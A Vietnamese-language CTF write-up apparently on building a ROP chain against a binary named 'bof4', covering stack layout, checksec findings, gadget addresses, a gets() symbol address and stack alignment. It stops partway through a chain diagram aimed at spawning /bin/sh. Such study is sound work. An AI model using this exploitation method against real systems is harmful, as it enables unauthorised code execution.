# Report : nghiên cứu bài ROPchain

> Ngày bắt đầu viết : 11/12/2026 - Ngày hoàn thành : 19/12/2026

**mục lục**

- [1.Danh mục hình vẽ](#1danh-mục-hình-vẽ)
- [2.Lời nói đầu](#2lời-nói-đầu)
- [3.Tổng quan về ROPchain](#3-tổng-quan-về-ropchain)
  - [3.1 ROPchain là gì?](#31-ropchain-là-gì)
  - [3.2 ROPchain hoạt động ra sao?](#32-ropchain-hoạt-động-ra-sao)
  - [3.3 Stack như thế nào khi ROP được thực thi?](#33-stack-như-thế-nào-khi-rop-được-thực-thi)
- [4.Debug và dịch ngược binary](#4debug-và-dịch-ngược-binary)
  - [4.1 Lỗ hổng hiện có](#41-lỗ-hổng-hiện-có)
  - [4.2 Tìm Gadget phù hợp](#42-tìm-gadget-phù-hợp)
  - [4.3 Tìm địa chỉ `gets()` symbol](#43-tìm-địa-chỉ-gets-symbol)
  - [4.4 Tìm địa chỉ của read-write section](#44-tìm-địa-chỉ-của-readwrite-section)
  - [4.5 Tìm Gadget `ret` cho stack alignment](#45-tìm-địa-chỉ-ret-cho-stack-alignment)
    - [4.5.1 Vì sao lại trích riêng phần này thay vì gộp chung?](#451-vì-sao-lại-trích-riêng-phần-này-thay-vì-gộp-chung)
    - [4.5.2 Tìm Gadget `ret` cho stack alignment](#452-tìm-gadget-ret-cho-stack-alignment)
- [5.Phân tích và gia công mã khai thác](#5phân-tích-và-gia-công-mã-khai-thác)
  - [5.1 Tính và phân tích stack để soạn Gadget](#51-tính-và-phân-tích-stack-để-soạn-gadget)
  - [5.2 Gia công mã khai thác](#52-gia-công-mã-khai-thác)
    - [5.2.1 Soạn biến chứa địa chỉ Gadget](#521-soạn-biến-chứa-địa-chỉ-gadget)
    - [5.2.2 Gửi địa chỉ qua `memcpy()`, `memset()` và padding vào bộ đệm](#522-gửi-địa-chỉ-qua-memcpy-memset-và-padding-vào-bộ-đệm)
    - [5.2.3 Đa tiến trình và bidirectional pipe với `fork()` và `execl()`](#5.2.3-đa-tiến-trình-và-bidirectional-pipe-với-fork-và-execl)
    - [5.2.4 Bidirectional I/O relay giao tiếp với chương trình mục tiêu](#524-bidirectional-io-relay-giao-tiếp-với-chương-trình-mục-tiêu)
    - [5.2.5 Lắp ráp thành một tập lệnh khai thác hoàn chỉnh](#525-lắp-ráp-thành-một-tập-lệnh-khai-thác-hoàn-chỉnh)
- [6.Khai thác và kiểm chứng](#6khai-thác-và-kiểm-chứng)
  - [6.1 Chạy mã, kiểm chứng và kết quả](#61-chạy-mã-kiểm-chứng-và-kết-quả)
- [7.Tổng kết](#7tổng-kết)
- [8.Tài liệu tham khảo](#8tài-liệu-tham-khảo)

---

## 1.Danh mục hình vẽ

- [Hình 4.1a: phân tích ngược với công cụ ghidra](#hinh-4-1-phan-tich-nguoc-voi-cong-cu-ghidra)
- [Hình 4.1b: phân tích các cơ chế bảo mật với công cụ checksec](#hinh-4-1-phan-tich-cac-co-che-bao-mat-voi-cong-cu-checksec)
- [Hình 4.1c: dịch ngược hợp ngữ để chứng minh chương trình có canary](#hinh-4-1-dich-nguoc-hop-ngu-de-chung-minh-chuong-trinh-co-canary)
- [Hình 4.2: sử dụng công cụ `Ropgadget` để tìm các Gadget phù hợp](#hinh-4-2-su-dung-cong-cu-ropgadget-de-tim-cac-gadget-phu-hop)
- [Hình 4.3: sử dụng công cụ `objdump` để tìm địa chỉ của `gets()` symbol](#hinh-4-3-su-dung-cong-cu-objdump-de-tim-dia-chi-cua-gets-symbol)
- [Hình 4.4a: kết quả trích xuất vùng địa chỉ read-write section](#hinh-4-4-ket-qua-trich-xuat-dia-chi-rw-section)
- [Hình 4.4b: kết quả trích xuất địa chỉ null-byte dùng làm vùng nhớ tạm](#hinh-4-4-ket-qua-trich-xuat-dia-chi-nullbyte-dung-lam-vung-nho-tam)
- [Hình 4.5.2: kết quả trích xuất địa chỉ Gadget ret](#hinh-4-5-2-ket-qua-trich-xuat-dia-chi-gadget-ret)
- [Hình 5.2.1: sử dụng `objdump` để dịch ngược và xác định giá trị giới hạn trong bộ đệm](#hinh-5-2-1-su-dung-objdump-de-dich-nguoc-va-xac-dinh-gia-tri-gioi-han-trong-bo-dem)
- [Hình 6.1a: khởi chạy đoạn mã khai thác](#hinh-6-1-chay-doan-ma-khai-thac)
- [Hình 6.1b: attach pid của tiến trình qua GDB/pwndbg](#hinh-6-1-attach-pid-gdb)
- [Hình 6.1c: continuing chương trình mục tiêu trong GDB/pwndbg](#hinh-6-1-continuing-program)
- [Hình 6.1d: chương trình đã vào shell sau khi nhập /bin/sh](#hinh-6-1-nhap-bin-sh)
- [Hình 6.1e: tiến trình đã thoát ra khỏi môi trường debug trong GDB/Pwndbg](#hinh-6-1-chuong-trinh-thoat-ra-trong-gdb)

---

## 2.Lời nói đầu

Bản báo cáo này ghi lại những thông tin, lời giải, cơ chế liên quan đến bài nhị phân. Chúng tôi sẽ liệt kê, phân tích và nêu cách thức hoạt động cũng như kiến thức cần thiết cho bài này. Chúng tôi đã thực hiện khai thác nó trong môi trường:

<div align="center">

| Môi trường	| Thông tin và phiên bản |
|:-|:-|
| Architecture |	`x86-64` |
| Operating System | `Arch Linux` |
| Kernel |	`Linux version 7.3.6-arch1-1 (linux@archlinux) (gcc (GCC) 16.2.1 20260810, GNU ld (GNU Binutils) 2.47) #1 SMP PREEMPT_DYNAMIC Tue, 24 Nov 2026 04:08:01 +0000` |
| Compiler | Không xác định |
| Binary format	| `ELF64` |
| Debugger | `GNU gdb (GDB) 18.1` và `Pwndbg: 2026.02.18 build: 80b8096ee (Linux), Python: 3.14.10 (main, Nov 4 2026, 18:21:50) [GCC 16.2.1 20260810]` |
| Disassembler | `Ghidra version 12.2, java version 27.0.1.1` |
| Security analysis	| `checksec version 3.2.0 (Built on 2026-06-21T19:27:36Z from Git SHA c8afc72)` |
| Target binary	| `bof4` |
| sha256sum | `bebe67063dc36d995e5328b19e7122f508c4e791d40936730664260f609c2bc0` |

</div>

> Các công cụ và kernel được sử dụng là phiên bản tại thời điểm thực hiện (tháng 12/2026).

các thông tin không xác định, chúng tôi đã tải bài nhị phân trên mạng và không rõ mã nguồn và trình biên dịch tại đó như thế nào. Các thông tin đã được liệt kê chính là môi trường đã giải bài nhị phân ấy.

---

## 3.Tổng quan về ROPchain
### 3.1 ROPchain là gì?

  Là một chuỗi dùng các lệnh hợp ngữ có sẵn trong chương trình (ROP) để nối thành một luồng thực thi (chương trình nhỏ) theo ý định của attacker và kết thúc bằng một lệnh chuyển điều khiển như (`ret`) nếu đã chiếm được quyền điều khiển (thường thao túng RIP qua BOF vulnerability) trước đó.

Nếu có một địa chỉ, trỏ đến dãy lệnh assembly và kết thúc với các mã chuyển điều khiển nêu trên, thì đó được gọi là Gadget. Ví dụ:

```
0x0000000000403e93 : xor eax, eax ; mov qword ptr [rbx + 0x18], rbx ; pop rbx ; ret
```

> Trích xuất từ công cụ `ROPgadget`

trong đó các địa chỉ như `0x0000000000403e93` trỏ đến các đoạn `xor eax, eax ; mov qword ptr [rbx + 0x18], rbx ; pop rbx ; ret`, chúng thường đi với nhau gắn lại thành một chuỗi như thế, `ret` là lệnh chuyển điều khiển, đây là một Gadget.

> [!NOTE]
> Gadget không phải một hàm, nó là một đoạn mã ngắn (thường chỉ gồm 1 đến vài lệnh assembly kết thúc bằng các câu lệnh chuyển điều khiển) được trích xuất từ các hàm có sẵn để kẻ tấn công xâu chuỗi lại nhằm điều khiển luồng thực thi. Còn hàm là một khối mã hoàn chỉnh được lập trình viên viết ra để thực hiện một tác vụ cụ thể

### 3.2 ROPchain hoạt động ra sao?

  Khi chương trình hoạt động và xem như attacker đã thao túng được RIP. Họ sẽ thực hiện viết 1 mã khai thác, nối các địa chỉ Gadget đã được tìm thấy trong công cụ `ROPgadget`. Thường cấu trúc như sau:

```
_________________________________________________________________________
| padding tới RIP | Gadget_address1 | Gadget_address2 | Gadget_address3 |
-------------------------------------------------------------------------
```

ví dụ với thanh ghi, nếu họ muốn nối lại theo `rax = 0, rdi = 1, rdx = 2`. Biết nó có địa chỉ như sau:
- POP RAX: `0xbeefbeef`
- POP RDI: `0x13371337`
- POP RDX: `0xtufftuff`

khi đó họ sẽ triển khai:

```
______________________________________________________________________
| padding tới RIP | 0xbeefbeef | 0 | 0x13371337 | 1 | 0xtufftuff | 2 |
----------------------------------------------------------------------
```

với giá trị `0`, trong C ta thường gán nó vào một biến và dùng `memset()` lấy địa chỉ cung cấp theo offset 8byte ở kiến trúc 64bit.

### 3.3 Stack như thế nào khi ROP được thực thi?

Stack chỉ đi từ địa chỉ thấp xuống là chiều của nó khi cấp phát thêm không gian, nếu dữ liệu ghi vào vùng đệm ấy thì địa chỉ vẫn tăng dần. RSP luôn trỏ đến đỉnh của ngăn xếp và RBP thường được lưu làm mốc (trong trường hợp hàm sử dụng frame pointer), cho sơ đồ :

```
	Địa chỉ cao

|  return address   | RBP+8
|-------------------|
|   saved RBP       | <-- RBP nằm ở đây luôn được lưu làm mốc
|-------------------|
|    canary         | RBP-8	  <-- Cái này ko phải hàm nào cũng có.
|                   |             Nhưng nó sẽ padding lên nếu không có,
|-------------------|             phụ thuộc cách compiler bố trí stack frame
| Local variables   |             và yêu cầu căn chỉnh.
|     buffer        |
|-------------------|
|      RSP          | <-- đây là đỉnh stack, thực tế nó phải qua thêm
                          các biến môi trường và điều khác nữa trong linux
                          nó không cố định suốt ở một chỗ đâu
	Địa chỉ thấp
```

> Sơ đồ minh họa một stack frame điển hình trên x86-64 khi compiler sử dụng frame pointer và stack protector. Vị trí thực tế của các thành phần phụ thuộc vào compiler, tùy chọn biên dịch và cấu trúc hàm.

Stack luôn phát triển từ địa chỉ cao xuống thấp nên đỉnh stack nằm ở vùng nhớ thấp nhất, trong khi dữ liệu trong local variables/buffer lại được ghi theo chiều ngược lại (từ thấp lên cao). Dựa vào nguyên lý này, chúng tôi có thể làm tràn vùng đệm trên để ghi đè lên saved RBP và return address:

```
________________________________________________________________________________________
| padding 'A' tới RIP và ghi đè ret | 0xbeefbeef | 0 | 0x13371337 | 1 | 0xtufftuff | 2 |
----------------------------------------------------------------------------------------
```

được thực thi, thì stack sẽ trông như sau:

```
Địa chỉ cao (tiến về 0x7ffff...)

Địa chỉ cao (Stack frame của hàm cha / vùng ghi tràn lên)

|    (hàm đích)     | RBP+56  <-- 
|-------------------|
|         0         | RBP+48  <-- Tham số cho Gadget 3 (pop rdi lấy số 0)
|-------------------|
|    0xbeefbeef     | RBP+40  <-- Gadget 3 (vd: pop rdi; ret)
|-------------------|
|         1         | RBP+32  <-- Tham số cho Gadget 2 (pop rsi lấy số 1)
|-------------------|
|    0x13371337     | RBP+24  <-- Gadget 2 (vd: pop rsi; ret)
|-------------------|
|         2         | RBP+16  <-- Tham số cho Gadget 1 (pop rdx lấy số 2)
|-------------------|
|    0xtufftuff     | RBP+8   <-- [return address cũ] Gadget 1 (vd: pop rdx; ret)          
|===================|             (Ngay sau lệnh leave, RSP trỏ ĐÚNG VÀO ĐÂY!)
|                   |
|   AAAAAAAAAAAA    | RBP     <-- [saved RBP cũ] Bị ghi đè
|-------------------|
| canary / AAAAAAAA | RBP-8   <-- Ghi đè vào, không phải chương trình nào cũng
|                   |             có canary.
|-------------------|
|                   |
|   AAAAAAAAAAAA    |         \
|   AAAAAAAAAAAA    |          } Vùng Local val 
|   AAAAAAAAAAAA    |         /
|-------------------|
|     RSP (cũ)      | <-- Đỉnh stack của hàm đang chạy (trước lệnh leave; ret)

    Địa chỉ thấp (tiến về 0x0000...)
```

dựa vào sơ đồ trên, RSP bị ghi đè bởi padding và RSP tăng lên 8 vì `leave` tương đương `mov rsp, rbp; pop rbp`, trong đó:
- `mov rsp, rbp`: gán giá trị hiện tại của RBP sang RSP.
- `pop rbp`: lấy giá trị tại khu vực mà RSP đang trỏ trong ngăn xếp và gán vào cho RBP. Vì thế RSP tăng lên 8 (`RSP + 8`).

như thế nó sẽ trỏ tới đúng vào return address, `ret` sẽ lấy địa chỉ trong đó gán vào RIP rồi thực thi.

> [!NOTE]
> Sau khi lệnh `pop` được chạy để cung cấp giá trị vùng nhớ mà RSP hiện đang trỏ tới trong stack vào bất thanh ghi nào, RSP luôn được tăng thêm 8.

Các giá trị trong khung ngăn xếp return address, saved RBP, canary (nếu có) sẽ bị ghi đè bởi ký tự `'A'`. Khi đến các vùng bên dưới thì từng cấu trúc địa chỉ của payload sẽ được đưa vào trong các vùng stack phía trên theo hướng địa chỉ cao. Về việc tràn sang địa chỉ cao hơn cũng khá dễ hiểu, ta cho một bộ đệm (buffer) chẳng hạn như `buf[16]`, địa chỉ đầu của nó là `0xffff12340` (minh họa). Theo lý thuyết, khi ta ghi các ký tự vào bộ đệm, địa chỉ sẽ tăng dần lên để chứa từng dữ liệu đó vào mỗi ô nhớ trong ngăn xếp, ví dụ ghi ký tự `'A'` vào nó:

<div align="center">

| bộ đệm | `buf[0]` | `buf[1]` | `buf[2]` | `buf[3]` |
|-|-|-|-|-|
| Ascii `'A'` | `0x41` | `0x41` | `0x41` | `0x41` |
| địa chỉ | `0xffff12340` | `0xffff12341` | `0xffff12342` | `0xffff12343` |

</div>

> [!NOTE]
> Trong một số biểu thức, giá trị kiểu `char` được chuyển đổi theo cơ chế integer promotions thành `int` hoặc `unsigned int`. Ký tự `'A'` có giá trị mã hóa tương ứng trong tập ký tự thực thi, trên môi trường ASCII-compatible thông thường, giá trị đó là `0x41`.

ta thấy, khi cung cấp vào bộ đệm thì địa chỉ sẽ tăng dần để chứa riêng các ký tự đầu vào. Vì vậy, khi vượt quá sức chứa của vùng nhớ ấy thì địa chỉ vẫn lớn dần lên các vùng khác ở phía trên, từ đó có thể ghi các địa chỉ/giá trị đè lên các lớp vốn có trong stack frame quan trọng được nêu trên giống trong hình minh họa.

> [!TIP]
> Để biết được địa chỉ thật của bộ đệm, nó thường xảy ra khi lệnh `sub rsp, 16` hay giá trị cao hơn thực thi trong chương trình. Chỉ cần cho lệnh đó chạy xong và xem đỉnh stack (giá trị RSP), kết quả đầu ra là địa chỉ thật của buffer.

- **Cách CPU fetch và thực thi các payload được ghi vào ngăn xếp?:** ta để ý, ở trong hình ngăn xếp trên, các tải trọng được cung cấp vào theo trình tự có chủ đích của attacker. Vậy phần này sẽ giải thích, luồng thực thi của nó như thế nào, ta cần hiểu rõ CPU chỉ hiểu và chạy các mã nhị phân, nó tuân theo cấu trúc của instruction encode chuẩn ISA, nghĩa là nó chạy tuần tự các lệnh (không nhiều thứ cùng lúc).

  Do đó, với ROPchain, nó là một mắt xích dây chuyền. Căn cứ vào hình minh họa, nếu địa chỉ `0xtufftuff` tại return address được thực thi sau khi lệnh `ret` đã chạy, thì tương đương `RIP = 0xtufftuff (pop rdx)` sẽ được thực hiện và cộng 8 vào RSP (`RSP + 8`). Ở đây, sau khi cộng theo quy tắc vào thanh ghi RSP, thì nó sẽ lia tới vùng ngăn xếp có địa chỉ cao hơn (nơi chứa địa chỉ trỏ tới giá trị `2`), mà lệnh `pop` trong hợp ngữ (ở trường hợp này) lại lấy địa chỉ trong stack hiện tại (sau khi cộng 8) nghĩa là giá trị tại thanh ghi đỉnh của ngăn xếp vào cho rdx. Chính vì thế `rdx = 2`, tuy nhiên về thực tế nó sẽ tiếp tục thực hiện nếu Gadget tuân theo kiểu `pop rdx; ret`, nếu không chương trình sẽ lỗi (thường là SIGSEGV). Một phần tùy thuộc vào Gadget được cung cấp và hiện có trong chương trình mục tiêu.

---

## 4.Debug và dịch ngược binary
### 4.1 Lỗ hổng hiện có

Phần này chúng tôi sẽ hiểu chương trình có gì và sẽ hoạt động thế nào, các cơ chế bảo mật hiện có. Đầu tiên chúng tôi nói đến ghidra và soi tổng quan xem, cấu trúc lẫn các hàm bên trong đó có gì:

<table>
<tr>
<td width="35%" length="50%">

<p align="center">
    <kbd>
      <img src="image/image0.png"/>
    </kbd>
</p>
<p align="center">
   <strong>Hình 4.1a: Phân tích ngược với công cụ Ghidra.</strong>
</p>


</td>
<td>

ở đây là chương trình chính trong bài, phần `init()` có trong đoạn mã khuyến nghị bỏ qua, vì phần đấy cấp phát bộ nhớ (không quá quan trọng). Cấu trúc của bài này khá đơn giản, in ra một chuỗi `Say something:` và yêu cầu nhập đầu vào cho hàm `gets()` truyền sang bộ đệm. Thoáng qua, ta đã thấy một lỗi buffer overflow do không kiểm tra trước kích thước và giới hạn của hàm `gets()`.

</td>
</tr>
</table>

Kế tiếp, chúng tôi tiến hành kiểm tra các cơ chế bảo vệ với `checksec`. 

<a id="hinh-4-1-phan-tich-cac-co-che-bao-mat-voi-cong-cu-checksec"></a>
<p align="center">
	<kbd>
	<img src="image/image1.png"/>
	</kbd>
</p>
<p align="center">
	<strong>Hình 4.1b: phân tích các cơ chế bảo mật với công cụ checksec.</strong>
</p>

như thế, kết quả cho thấy chương trình :
+ `NO-PIE`: điều này khiến cấu trúc nhị phân vốn có từ khi biên dịch của nó không thể bị can thiệp bởi cơ chế như ASLR, các địa chỉ của nó luôn cố định cho mỗi lần chạy. Tuy nhiên, điều đó không vô hiệu hóa ASLR trên toàn bộ tiến trình, các vùng như shared libraries, stack Heap, memory mapping. Vẫn có thể được ASLR ngẫu nhiên hóa.
+ `NX enabled`: không cho thực thi trên ngăn xếp.
+ `Canary found`: đây là điều đáng để ý nhất, nhìn vào cứ ngỡ là không thi hành khai thác được lỗi tràn bộ đệm, nhưng hãy nhìn lại hình ảnh debug của ghidra ta thấy hoàn toàn không có câu điều kiện nào liên quan tới cơ chế này.

**Từ kết luận trên, chúng tôi rút ra một lưu ý:** `checksec` báo "Canary Found" không có nghĩa là tất cả các hàm trong binary đều được bảo vệ bằng stack canary, nó cho biết binary có dấu hiệu sử dụng cơ chế stack protector. Nhưng riêng thông tin đó chưa đủ kết luận là cái ta nhắm tới được bảo vệ, vậy nên `main()` không có cơ chế này, tuy nhiên `printf()` lại tồn tại nó:

<a id="hinh-4-1-dich-nguoc-hop-ngu-de-chung-minh-chuong-trinh-co-canary"></a>

<p align="center">
	<kbd>
	<img src="image/image3.png"/>
	</kbd>
</p>
<p align="center">
	<strong>Hình 4.1c: dịch ngược hợp ngữ để chứng minh chương trình có canary.</strong>
</p>

đó cũng là lý do `checksec` đưa ra kết quả chương trình có sử dụng canary.

### 4.2 Tìm Gadget phù hợp

Trong quá trình xây dựng một ROPchain hoàn chỉnh, ta cần những Gadget phù hợp và phục vụ cho mục đích. Chúng tôi dùng công cụ `ROPgadget` để thực thi công việc này và lọc ra những chuỗi lệnh cần thiết:

> ROPgadget --binary bof4 | grep -iE 'pop rax || pop rdi || pop rsi || pop rdx || syscall'

<a id="hinh-4-2-su-dung-cong-cu-ropgadget-de-tim-cac-gadget-phu-hop"></a>

<p align="center">
	<kbd>
	<img src="image/image2.png" alt="ROPgadget"/>
	</kbd>
</p>
<p align="center">
	<strong>Hình 4.2: sử dụng công cụ ROPgadget để tìm các Gadget phù hợp.</strong>
</p>

kết quả, có 4 Gadget chúng tôi xem là phù hợp để góp phần thực hiện cuộc khai thác. Ý tưởng khá đơn giản, chỉ cần thiết lập 3 thanh ghi, syscall number và gọi shell `"/bin/sh"` là hoàn thành. Hãy lưu ý các đoạn sau những chuỗi lệnh kết quả, ta không chỉ chú tâm đến những đoạn mã hợp ngữ nổi bật theo ý muốn của mình mà đánh quên các mã sau nó, cho ví dụ một Gadget vừa tìm được :

```
0x00000000004043e4 : pop rdx ; add rsp, 0x28 ; ret
```

Gadget này có tác động phụ đáng chú ý, nó sẽ thực hiện lệnh `pop rdx` nhưng cũng sẽ chạy thêm mã `add rsp, 0x28` kế tiếp. Nếu ta không tinh ý kỹ, thì sẽ dính bẫy ra các lỗi khó lường trước được (thường sẽ truy cập sâu vào các biến môi trường trên ngăn xếp và gây `SIGSEGV` mà không rõ lý do) vì stack sẽ đi theo chiều địa chỉ tăng dần thêm `0x28` sau khi lệnh được thực thi.

### 4.3 Tìm địa chỉ `gets()` symbol

Việc này cần thiết vì nếu đã ghi đè `ret` thông qua buffer overflow hoàn tất, ta cần khởi chạy `gets()` để tiến hành nhập vào chuỗi `/bin/sh`, nguyên nhân là nó không tồn tại trong bài nhị phân hiện tại. Để làm được việc này, chúng tôi dùng `objdump` để trích xuất bảng symbol hiện có trong chương trình, do bài này chưa thông qua cơ chế xóa các tên hàm trong đó:

> objdump -t bof4

<a id="hinh-4-3-su-dung-cong-cu-objdump-de-tim-dia-chi-cua-gets-symbol"></a>

<p align="center">
	<kbd>
	<img src="image/image4.png" alt="Symbol gets()"/>
	</kbd>
</p>
<p align="center">
	<strong>Hình 4.3: sử dụng công cụ objdump để tìm địa chỉ của gets() symbol.</strong>
</p>

kết quả cho thấy, nó nằm ở địa chỉ `0x0000000000401510`.

### 4.4 Tìm địa chỉ của read-write section

Khi truy cập địa chỉ trỏ đến symbol `gets()` và nhập vào một dữ liệu, ta cần phải có một bộ lưu trữ/vùng nhớ đệm tạm thời để chứa chuỗi đó, chính là mục đích của phần này. Để tìm được một vùng địa chỉ như thế, chúng tôi cần debug chương trình và rà soát các địa chỉ tĩnh trong đó sao cho phát hiện các vùng nhớ chưa được sử dụng (thường sẽ là vùng null-byte). Trước hết, chúng tôi cần phải xác định xem, vùng địa chỉ tĩnh của chương trình đang ở phạm vi bắt đầu - kết thúc nào bằng lệnh `vmmap` trong GDB/pwndbg :

<a id="hinh-4-4-ket-qua-trich-xuat-dia-chi-rw-section"></a>
<p align="center">
	<kbd>
	<img src="image/image5.png"/>
	</kbd>
</p>
<p align="center">
	<strong>Hình 4.4a: kết quả trích xuất vùng địa chỉ read-write section.</strong>
</p>

kết quả cho thấy, các địa chỉ bắt đầu từ `0x7ffff7` là thuộc vùng chịu ảnh hưởng của cơ chế bảo mật ASLR, còn nếu xuất phát từ `0x7ffffff` là của stack, cả hai kết quả đấy không thể dùng được vì nó bị xáo trộn cho mỗi lần chạy và không có đủ hai quyền đọc-ghi để lưu trữ giá trị được nhập vào từ `gets()`. Tuy nhiên, riêng phạm vi `0x406000 - 0x408000` rất lý tưởng vì nó không bị ngẫu nhiên hóa và có thể đọc-ghi được, nên chúng tôi sẽ lựa chọn vùng này.

Tiếp theo, cần phải biết trong phạm vi đó, cụ thể những địa chỉ gì mà chương trình chưa sử dụng, còn trống để thích hợp bộ nhớ tạm cho chuỗi đầu vào. Do đó, chúng tôi sẽ bắt đầu tìm kiếm nó bằng lệnh `x/50gx 0x406000` để trích xuất các giá trị thập lục phân trong từng địa chỉ:

<a id="hinh-4-4-ket-qua-trich-xuat-dia-chi-nullbyte-dung-lam-vung-nho-tam"></a>

<p align="center">
	<kbd>
	<img src="image/image6.png"/>
	</kbd>
</p>
<p align="center">
    <strong>Hình 4.4b: kết quả trích xuất địa chỉ null-byte dùng làm vùng nhớ tạm.</strong>
</p>

> Do tính năng của pwndbg, `x/50gx` sẽ luôn trích xuất tiếp khi ấn enter liên tục. Nên mới có hiện tượng ô nhập lệnh trống mà vẫn hiện kết quả

kết quả, chúng tôi đã cố tình chừa đi (không tô mờ) những mẫu địa chỉ đã và chưa được sử dụng cho mục đích dễ dàng nhận diện sự khác biệt hơn. Ở đây, với những dãy rối loạn chẳng hạn như `0x00000008070c7606	0x0000000000000000`, nghĩa là chúng đã được sử dụng và không còn nguyên vẹn vùng nhớ nữa, nếu dùng nó làm bộ đệm cho chuỗi đầu vào thì sẽ gây lỗi trong việc khai thác với xác suất rất cao. Còn những dãy hoàn hảo giống như `0x0000000000000000	0x0000000000000000` trong địa chỉ `0x406c80`, là vùng lý tưởng để làm bộ nhớ đệm cho dữ liệu, nên chúng tôi sẽ lựa chọn địa chỉ này.

### 4.5 Tìm Gadget `ret` cho stack alignment
#### 4.5.1 Vì sao lại trích riêng phần này thay vì gộp chung?

Vì phần này cần giải thích kỹ, nếu không sẽ khó hiểu tại sao lại cần Gadget này. Khi thực hiện khai thác, cần phải đảm bảo độ chính xác của stack alignment cho ngăn xếp hay còn được gọi là căn chỉnh ngăn xếp, chúng được hiểu rằng khi thực hiện một lời gọi hàm thông thường bằng `call`, địa chỉ RSP ngay trước lệnh `call` phải chia hết cho 16, vì `call` đẩy địa chỉ trả về (8 byte) lên stack, tại điểm bắt đầu thực thi hàm được gọi, thông thường `RSP mod 16 = 8`.
- **Ví dụ minh họa:** trạng thái trước `call` có địa chỉ `0x1000` và nó chia hết cho 16, nhưng sau khi `call` đẩy return address thì lại giảm xuống còn `0x0ff8` lúc này `RSP mod 16 = 8`.

Lý do khiến địa chỉ giảm xuống trong phần minh họa, khá đơn giản vì thanh ghi RSP luôn trỏ đến đỉnh của ngăn xếp, nó luôn đi theo hướng (cao -> thấp) nên việc gọi `call` tương ứng `0x1000 - 8 = 0x0ff8` là điều rất dễ hiểu. Còn biểu thức `RSP mod 16 = 8`, biểu thị trạng thái căn chỉnh stack tại một thời điểm nhất định trong quy ước gọi hàm System V AMD64 ABI. Chúng tôi sẽ giải thích biểu thức này thật kỹ, vì nó liên quan mật thiết đến câu trả lời "vì sao lại căn chỉnh ngăn xếp khi khai thác bài nhị phân này?". Đầu tiên, nó không chỉ là phép chia lấy dư, mà còn có hai trạng thái rất quan trọng, trong đó:
+ **Kết quả là 0**: đây là trạng thái thứ nhất, cũng là quy ước thông thường của System V AMD64 ABI ngay trước khi thực hiện lệnh `call`. Khi nó gọi một hàm gì đó, ngay tại trước khi hoàn tất quá trình ấy, địa chỉ của thanh ghi RSP sẽ chia hết cho 16 mà không dư gì. Đại diện cho địa chỉ hiện đang được căn chỉnh hoàn toàn tương ứng với RSP đang nằm đúng tại một ranh giới chia hết cho 16 byte.
+ **Kết quả là 8**: đây là trạng thái thứ hai, khi bắt đầu thực thi một hàm sau khi đã được gọi bởi lệnh `call`. Địa chỉ của RSP phải dư 8 khi chia cho 16 `RSP mod 16 = 8`, kết quả này đại diện cho vị trí lệch 8byte tương ứng với RSP đang nằm ở vị trí lệch 8 byte so với ranh giới 16 byte.

Tiếp theo, cần phải hiểu tại sao ABI lại cho hai trạng thái và ý nghĩa như thế cũng như sau khi thực thi lệnh `call` địa chỉ RSP phải dư 8. Vì trước khi hoặc sắp chạy lệnh `call`, địa chỉ lúc đó là giá trị căn chỉnh hoàn toàn (chia hết cho 16 - không dư), nhưng sau khi thực thi nó, lệnh sẽ tự động giảm RSP đi 8, vì vậy giá trị của thanh ghi ấy sau khi giảm sẽ dư 8 khi thực hiện lại biểu thức chia trên, cũng đồng nghĩa là sự khởi chạy và bắt đầu của hàm được gọi. Điều này tuân thủ ABI và giúp các lệnh hợp ngữ - mã máy sâu bên trong hệ thống sẽ hoạt động đúng/ổn định.

Nếu như trường hợp giả định, địa chỉ căn chỉnh hoàn toàn (chia hết 16 - không có dư) sau khi gọi `call` cũng như đại diện cho sự bắt đầu của hàm lệnh. Nó vẫn sẽ hoạt động nhưng điều này vi phạm nguyên tắc của ABI, như thế tồn tại vài tập lệnh - mã máy bên trong hệ thống hay chương trình sẽ gặp một số vấn đề khi hoạt động, chẳng hạn như các tập SIMD `movaps xmm0, XMMWORD PTR [rsp]`, trong đó `movaps` với toán hạng bộ nhớ yêu cầu địa chỉ phải căn chỉnh 16 byte. Nếu địa chỉ bộ nhớ không đáp ứng điều đó theo quy tắc, lệnh có thể gây ra `#GP` (General Protection Exception), thường dẫn tới SIGSEGV trên Linux.

Cũng cần hiểu chính xác, lệch hai trạng thái hay vi phạm ABI không tự động gây lỗi, `RSP mod 16 = 8` cũng không đảm bảo mọi địa chỉ truy cập đều căn chỉnh. Vấn đề chỉ xuất hiện khi nhu cầu căn chỉnh của các tập lệnh đặc biệt trong mã mà bộ nhớ hay địa chỉ không đáp ứng được. Đó cũng là lý do vì sao khi khai thác ROPchain bài này, chúng tôi cần phải dùng thêm Gadget `ret` để căn chỉnh lại bộ nhớ nhưng vẫn giữ nguyên cơ chế hoạt động, chỉ đơn giản là tránh những lỗi không mong muốn và kỳ vọng công đoạn sẽ ổn định hơn trong quá trình.

#### 4.5.2 Tìm Gadget `ret` cho stack alignment

Tương tự, chúng tôi vẫn sẽ sử dụng công cụ `ROPgadget` để tìm nó:

<a id="hinh-4-5-2-ket-qua-trich-xuat-dia-chi-gadget-ret"></a>

<p align="center">
	<kbd>
	<img src="image/image7.png"/>
	</kbd>
</p>
<p align="center">
    <strong>Hình 4.5.2: kết quả trích xuất địa chỉ Gadget ret.</strong>
</p>

kết quả thu được, địa chỉ của nó là `0x0000000000401002` và sẽ được sử dụng trong quá trình xây dựng ROP chain.

---

## 5.Phân tích và gia công mã khai thác
### 5.1 Tính và phân tích stack để soạn Gadget

Khi đã tìm xong các địa chỉ/Gadget cần thiết, điều quan trọng là chúng tôi phải hiểu nó hoạt động và cấu trúc sẽ được thành lập như thế nào trên ngăn xếp trước khi thực hiện gia công tải trọng hay kịch bản để khai thác lỗ hổng trong chương trình. Do đó, việc phân tích stack là điều quan trọng và cần thiết, góp vai trò xác định hướng đi và thiết lập vị trí của địa chỉ/Gadget rời rạc thành một payload có tổ chức và rõ ràng. Căn cứ vào các địa chỉ, nguyên liệu đã tìm được, chúng tôi khai triển sơ đồ sau:

```
          Địa chỉ cao
          (0xFFFFFFFF)

          ._________________.      .__________.
RBP+144   |    Gadget 13    | ---> | 0x40132e | <- Syscall tại RBP+144 vì cộng thêm padding 0x28 'B'
          |_________________|      |__________|
RBP+104   |    Gadget 12    | ---> | BBBBBBBB | <- Padding 0x28 'B'
          |_________________|      |__________|
RBP+96    |    Gadget 11    | ---> | tmp_zero | <- địa chỉ trỏ đến giá trị 0
          |_________________|      |__________|
RBP+88    |    Gadget 10    | ---> | 0x4043e4 | <- POP Rdx; add rsp, 0x28; ret
          |_________________|      |__________|
